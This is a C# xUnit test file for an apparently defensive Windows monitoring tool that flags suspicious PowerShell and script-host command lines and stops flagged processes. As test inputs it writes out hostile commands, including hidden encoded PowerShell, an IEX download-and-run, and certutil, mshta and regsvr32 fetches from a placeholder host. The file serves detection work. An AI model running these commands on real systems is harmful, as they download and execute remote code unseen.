using Nirapotta.Core.Ipc;
using Nirapotta.Core.Notifications;
using Nirapotta.Core.Rules;
using Nirapotta.Core.Watch;
using Xunit;

namespace Nirapotta.Core.Tests;

/// <summary>Decision 042: hidden PowerShell and Windows' script tools, judged by their command line.</summary>
public class CommandWatchTests
{
    private static readonly RiskEngine Engine = new(RuleSet.LoadEmbedded());
    private const string Ps = @"C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe";
    private const long Started = 134_100_000_000_000_000;

    private static IReadOnlyList<Finding> Judge(string path, string commandLine, int pid = 4242) =>
        LaunchJudge.Judge(Engine, CommandWatch.Entry(path, commandLine, pid, Started));

    private static string? Rule(string path, string commandLine) => Judge(path, commandLine).SingleOrDefault()?.RuleId;

    [Theory]
    [InlineData(Ps, true)]
    [InlineData(@"C:\Program Files\PowerShell\7\pwsh.exe", true)]
    [InlineData(@"C:\Windows\System32\MSHTA.EXE", true)]
    [InlineData(@"C:\Windows\System32\wscript.exe", true)]
    [InlineData(@"C:\Windows\System32\notepad.exe", false)]
    [InlineData(@"C:\Users\a\Downloads\powershell-setup.exe", false)]
    [InlineData(null, false)]
    public void OnlyPowerShellAndScriptToolsHaveTheirCommandRead(string? path, bool watched) =>
        Assert.Equal(watched, CommandWatch.Watches(path));

    [Fact]
    public void AnEntryCarriesTheArgumentsAndTheProcessButNoFileToQuarantine()
    {
        var e = CommandWatch.Entry(Ps, $"\"{Ps}\" -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", 4242, Started);
        Assert.Equal("-NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", e.Arguments);
        Assert.Matches(@"^powershell\.exe #[0-9a-f]{8}$", e.Name);
        Assert.Equal(4242, e.ProcessId);
        Assert.Equal(Started, e.ProcessStarted);
        Assert.Null(e.Sha256);
    }

    [Fact]
    public void TheSameCommandIsOneFindingAndADifferentOneIsAnother()
    {
        Assert.Equal(CommandWatch.Tag("-w hidden -c x"), CommandWatch.Tag("  -W Hidden -C X "));
        Assert.NotEqual(CommandWatch.Tag("-w hidden -c x"), CommandWatch.Tag("-w hidden -c y"));
        Assert.Equal(CommandWatch.FilterKey(Ps, $"\"{Ps}\" -c a"), CommandWatch.FilterKey(Ps, $"{Ps} -c a"));
    }

    [Theory]
    // Encoded commands, download-and-run, base64 decoding: WIN-012 (high).
    [InlineData("powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "WIN-012")]
    [InlineData("powershell -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://x.example/a'))\"", "WIN-012")]
    [InlineData("powershell.exe –windowstyle hidden -command \"iwr http://x.example/p.exe -OutFile $env:TEMP\\p.exe\"", "WIN-012")]
    [InlineData("powershell -c \"[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aGk='))\"", "WIN-012")]
    [InlineData("powershell -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "WIN-012")]
    // A hidden window or a download alone: WIN-013 (medium; updaters do it too).
    [InlineData("powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"C:\\Program Files\\Vendor\\update.ps1\"", "WIN-013")]
    [InlineData("powershell -NoProfile -Command \"Invoke-WebRequest https://vendor.example/v.json -OutFile v.json\"", "WIN-013")]
    // What people and programs ordinarily run: nothing.
    [InlineData("powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", null)]
    [InlineData("powershell.exe -NoProfile -ExecutionPolicy Unrestricted -Command Get-MpPreference", null)]
    [InlineData("powershell.exe -WorkingDirectory C:\\Users\\a -NoExit", null)]
    [InlineData("powershell.exe", null)]
    public void PowerShellCommands(string commandLine, string? rule) => Assert.Equal(rule, Rule(Ps, commandLine));

    [Theory]
    [InlineData(@"C:\Windows\System32\mshta.exe", "mshta.exe http://x.example/a.hta", "WIN-014")]
    [InlineData(@"C:\Windows\System32\regsvr32.exe", "regsvr32 /s /n /u /i:http://x.example/x.sct scrobj.dll", "WIN-014")]
    [InlineData(@"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://x.example/a.exe a.exe", "WIN-014")]
    [InlineData(@"C:\Windows\System32\regsvr32.exe", "regsvr32 /s \"C:\\Program Files\\App\\a.dll\"", null)]
    [InlineData(@"C:\Windows\System32\wscript.exe", "\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\a\\Downloads\\invoice_bkash.js\"", "WIN-015")]
    [InlineData(@"C:\Windows\System32\wscript.exe", "wscript.exe \"C:\\Users\\a\\AppData\\Local\\Temp\\Temp1_statement.zip\\statement.vbs\"", "WIN-015")]
    [InlineData(@"C:\Windows\System32\wscript.exe", "wscript.exe //B \"C:\\Program Files\\App\\run.vbs\"", null)]
    public void WindowsScriptTools(string path, string commandLine, string? rule) => Assert.Equal(rule, Rule(path, commandLine));

    [Fact]
    public void AFlaggedCommandCanBeStoppedButItsProgramIsNeverQuarantined()
    {
        var f = Assert.Single(Judge(Ps, "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", pid: 777));
        Assert.Equal(new ProcessRef(777, Started, Ps), f.Process);
        Assert.Null(f.Path);
        Assert.Null(f.Sha256);
        Assert.StartsWith("Process: powershell.exe #", f.Subject, StringComparison.Ordinal);
        Assert.Contains("-enc", f.Detail, StringComparison.Ordinal);
    }

    [Fact]
    public void TheAlertNamesTheProcessExactly()
    {
        var f = Judge(Ps, "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", pid: 777);
        var (alerts, _) = FindingAlerts.Diff(new Assessment(0, f, 0, 1), []);
        var facts = Assert.Single(alerts).Facts;
        Assert.Equal("777", facts["pid"]);
        Assert.Equal(Started.ToString(System.Globalization.CultureInfo.InvariantCulture), facts["started"]);
        Assert.Equal(Ps, facts["image"]);
        Assert.Equal("", facts["path"]); // no "stop and quarantine" on powershell.exe
    }

    [Fact]
    public void TwoDifferentHiddenCommandsAreTwoAlerts()
    {
        var a = Judge(Ps, "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA");
        var b = Judge(Ps, "powershell -w hidden -enc ZQBjAGgAbwAgAGgAaQAgAHQAaABlAHIAZQAgAHgAeAB4");
        var (first, seen) = FindingAlerts.Diff(new Assessment(0, a, 0, 1), []);
        var (second, seen2) = FindingAlerts.Diff(new Assessment(0, b, 0, 1), seen);
        var (again, _) = FindingAlerts.Diff(new Assessment(0, a, 0, 1), seen2);
        Assert.Single(first);
        Assert.Single(second);
        Assert.Empty(again); // the same command started again by a task is not news
    }

    private static AlertDto Alert(string kind, int pid, long started, string image = Ps) =>
        new(kind, "High", DateTimeOffset.UnixEpoch, new Dictionary<string, string>
        {
            ["rule"] = "WIN-012",
            ["pid"] = pid.ToString(System.Globalization.CultureInfo.InvariantCulture),
            ["started"] = started.ToString(System.Globalization.CultureInfo.InvariantCulture),
            ["image"] = image,
        });

    [Fact]
    public void TheAdminHelperStopsOnlyAProcessTheServiceFlagged()
    {
        Assert.Equal(new ProcessRef(777, Started, Ps), CommandAuthority.FlaggedProcess(777, Started, [Alert("finding", 777, Started)], null));
        // A reused process id: same number, another start time.
        Assert.Null(CommandAuthority.FlaggedProcess(777, Started + 1, [Alert("finding", 777, Started)], null));
        Assert.Null(CommandAuthority.FlaggedProcess(778, Started, [Alert("finding", 777, Started)], null));
        // Only "finding" alerts name a process.
        Assert.Null(CommandAuthority.FlaggedProcess(777, Started, [Alert("new-task", 777, Started)], null));
        // Flagged at a scan without an alert (medium).
        var scan = Judge(Ps, "powershell -NoProfile -WindowStyle Hidden -File C:\\x.ps1", pid: 900);
        Assert.Equal(900, CommandAuthority.FlaggedProcess(900, Started, [], scan)?.Pid);
    }

    [Fact]
    public void BrokenFactsNameNoProcess()
    {
        var a = new AlertDto("finding", "High", DateTimeOffset.UnixEpoch, new Dictionary<string, string> { ["pid"] = "-1", ["started"] = "x", ["image"] = Ps });
        Assert.Null(CommandAuthority.Ref(a));
        Assert.Null(CommandAuthority.Ref(Alert("finding", 777, Started, image: "")));
    }

    [Fact]
    public void AHiddenCommandLowersTheLiveScoreAtOnce()
    {
        var live = new LiveScore(Engine);
        live.Reset(Engine.Assess([], []), DateTimeOffset.UnixEpoch);
        Assert.True(live.Add(Judge(Ps, "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"), DateTimeOffset.UnixEpoch));
        Assert.True(live.Current!.Value.Score <= 49);
    }
}
